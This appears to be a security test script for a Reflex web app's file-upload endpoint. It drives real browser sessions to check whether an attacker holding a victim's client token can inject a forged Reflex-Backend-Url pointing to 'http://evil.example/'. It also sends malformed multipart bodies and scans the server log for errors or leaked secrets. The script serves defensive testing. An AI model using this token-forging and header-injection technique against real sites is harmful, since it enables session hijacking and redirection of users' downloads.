"""Upload endpoint probes with a real browser session (cookies via the context's APIRequestContext):
(1) cross-client: an attacker who knows the victim's client token posts an upload with a forged Reflex-Backend-Url
    (no cookie / the attacker's own session cookie); then the victim's router.session.backend_url and download url.
(2) #8217: malformed multipart bodies (a plain form field named files, mixed, empty, wrong content type, bad boundary).
usage: d_upload_probe.py <page url> <hello.txt> <server log> [--out f.json]"""
import json
import re
import sys
import time

from playwright.sync_api import sync_playwright

URL, FILE, LOG = sys.argv[1:4]
OUT = sys.argv[sys.argv.index("--out") + 1] if "--out" in sys.argv else None
SECRET = "SECRET-FIELD-CONTENT-12345"
B = "qaBOUNDARY123"


def wait_text(pg, sel, pat, timeout=20):
    end = time.time() + timeout
    last = None
    while time.time() < end:
        try:
            last = pg.inner_text(sel, timeout=1000)
            if re.fullmatch(pat, last, re.S):
                return last
        except Exception as e:  # noqa: BLE001
            last = f"ERR {type(e).__name__}"
        time.sleep(0.2)
    return last


def part(name, value, filename=None, ctype=None):
    disp = f'form-data; name="{name}"' + (f'; filename="{filename}"' if filename is not None else "")
    head = f"--{B}\r\nContent-Disposition: {disp}\r\n" + (f"Content-Type: {ctype}\r\n" if ctype else "") + "\r\n"
    return head.encode() + (value if isinstance(value, bytes) else value.encode()) + b"\r\n"


def body(*parts):
    return b"".join(parts) + f"--{B}--\r\n".encode()


def log_delta(pos):
    with open(LOG, errors="replace") as f:
        f.seek(pos)
        txt = f.read()
    return txt


out = {}
with sync_playwright() as p:
    br = p.chromium.launch()
    vctx = br.new_context(accept_downloads=True)
    victim = vctx.new_page()
    captured = {}
    victim.on("request", lambda r: captured.update(url=r.url, headers=r.all_headers()) if "/_upload" in r.url and r.method == "POST" else None)
    frames = []
    victim.on("websocket", lambda ws: ws.on("framereceived", lambda f: frames.extend(re.findall(r'"_download".*?"url":\s*"([^"]*)"', f)) if isinstance(f, str) else None))
    victim.goto(URL)
    wait_text(victim, "#count", r"\d+")
    time.sleep(0.6)
    victim.set_input_files("#up1 input[type=file]", FILE)
    time.sleep(0.3)
    victim.click("#send")
    wait_text(victim, "#uploaded", r"hello.txt:6", 8)
    up_url = captured["url"]
    h = captured["headers"]
    token, handler = h["reflex-client-token"], h["reflex-event-handler"]
    out["honest_upload"] = {"url": up_url, "handler": handler, "backend_url_header": h.get("reflex-backend-url"),
                            "sent_headers": sorted(k for k in h if k.startswith("reflex") or k in ("origin", "cookie"))}
    print("honest:", json.dumps(out["honest_upload"]), flush=True)
    stream_handler = handler.replace("handle_upload", "handle_upload_stream")
    dl_handler = handler.replace("handle_upload", "handle_upload_dl")
    good = body(part("files", b"hello\n", filename="x.txt", ctype="text/plain"))
    origin = re.match(r"https?://[^/]+", URL).group(0)

    def post(req, name, data, hdrs, ctype=f"multipart/form-data; boundary={B}"):
        pos = len(open(LOG, "rb").read())
        headers = {"Origin": origin, **hdrs}
        if ctype:
            headers["Content-Type"] = ctype
        try:
            r = req.post(up_url, headers=headers, data=data)
            res = {"status": r.status, "body": r.text()[:300]}
        except Exception as e:  # noqa: BLE001
            res = {"error": f"{type(e).__name__}: {str(e)[:200]}"}
        time.sleep(0.8)
        d = log_delta(pos)
        res["log_traceback"] = d.count("Traceback")
        res["log_has_secret"] = SECRET in d
        lines = [l.strip()[:200] for l in d.splitlines() if re.search(r"Error|error|Warning|warn|Refus|Reject|40\d|500", l) and "Debug:" not in l]
        res["log_lines"] = lines[:6]
        out[name] = res
        print(name, json.dumps(res), flush=True)
        return res

    # (1) cross-client forging
    evil = "http://evil.example/"
    anon = p.request.new_context()
    post(anon, "xclient_no_cookie", good, {"Reflex-Client-Token": token, "Reflex-Event-Handler": dl_handler, "Reflex-Backend-Url": evil})
    actx = br.new_context()
    apg = actx.new_page()
    apg.goto(URL)
    wait_text(apg, "#count", r"\d+")
    time.sleep(0.6)
    post(actx.request, "xclient_attacker_cookie", good, {"Reflex-Client-Token": token, "Reflex-Event-Handler": dl_handler, "Reflex-Backend-Url": evil})
    out["victim_bu_rendered_after_attack"] = victim.inner_text("#bu")
    del frames[:]
    victim.click("#dl_bg")
    time.sleep(1.5)
    victim.click("#see")
    out["victim_after_attack"] = {"bu_rendered": victim.inner_text("#bu"), "handler": wait_text(victim, "#seen", r"see\|.*", 5), "download_urls": list(frames)}
    print("victim_after_attack", json.dumps(out["victim_after_attack"]), flush=True)
    # (2) #8217 malformed multipart, own session
    hh = {"Reflex-Client-Token": token, "Reflex-Event-Handler": handler}
    hs = {"Reflex-Client-Token": token, "Reflex-Event-Handler": stream_handler}
    post(vctx.request, "ok_file", good, hh)
    post(vctx.request, "plain_field_files", body(part("files", SECRET)), hh)
    post(vctx.request, "mixed_file_then_field", body(part("files", b"hello\n", filename="x.txt"), part("files", SECRET)), hh)
    post(vctx.request, "mixed_field_then_file", body(part("files", SECRET), part("files", b"hello\n", filename="x.txt")), hh)
    post(vctx.request, "other_field_only", body(part("foo", SECRET)), hh)
    post(vctx.request, "file_under_other_name", body(part("foo", SECRET.encode(), filename="x.txt")), hh)
    post(vctx.request, "empty_filename", body(part("files", SECRET.encode(), filename="")), hh)
    post(vctx.request, "no_parts", body(), hh)
    post(vctx.request, "empty_body", b"", hh)
    post(vctx.request, "json_body", json.dumps({"files": SECRET}).encode(), hh, ctype="application/json")
    post(vctx.request, "urlencoded", f"files={SECRET}".encode(), hh, ctype="application/x-www-form-urlencoded")
    post(vctx.request, "no_boundary", good, hh, ctype="multipart/form-data")
    post(vctx.request, "wrong_boundary", good, hh, ctype="multipart/form-data; boundary=other")
    post(vctx.request, "truncated", good[:-20], hh)
    post(vctx.request, "stream_plain_field_files", body(part("files", SECRET)), hs)
    post(vctx.request, "stream_ok_file", good, hs)
    post(vctx.request, "stream_other_field_only", body(part("foo", SECRET)), hs)
    post(vctx.request, "missing_handler", good, {"Reflex-Client-Token": token})
    post(vctx.request, "unknown_handler", good, {"Reflex-Client-Token": token, "Reflex-Event-Handler": handler + "_nope"})
    post(vctx.request, "non_upload_handler", good, {"Reflex-Client-Token": token, "Reflex-Event-Handler": handler.replace("handle_upload", "inc")})
    post(vctx.request, "missing_token", good, {"Reflex-Event-Handler": handler})
    victim.click("#inc")
    out["victim_alive_after"] = wait_text(victim, "#count", r"1", 5)
    print("victim_alive_after", out["victim_alive_after"])
    # (3) own session, forged header: the value lands in this client's own state and events only
    hplain = {"Reflex-Client-Token": token, "Reflex-Event-Handler": handler}
    evil = "http://evil.example:8100/"
    post(vctx.request, "own_forged_header", good, {**hplain, "Reflex-Backend-Url": evil})
    out["own_bu_rendered_after_forged_upload"] = victim.inner_text("#bu")
    post(vctx.request, "own_then_invalid_header", good, {**hplain, "Reflex-Backend-Url": "http://evil.example/a b/"})
    post(vctx.request, "own_then_no_header", good, hplain)
    out["own_bu_rendered_after_headerless_upload"] = victim.inner_text("#bu")
    del frames[:]
    post(vctx.request, "own_no_header_dl", good, {"Reflex-Client-Token": token, "Reflex-Event-Handler": dl_handler})
    time.sleep(1.5)
    out["own_headerless_upload_download_event"] = list(frames)
    out["own_page_url_after"] = victim.url
    print("own:", json.dumps({k: v for k, v in out.items() if k.startswith("own_") and not isinstance(v, dict)}), flush=True)
    br.close()
if OUT:
    json.dump(out, open(OUT, "w"), indent=1)
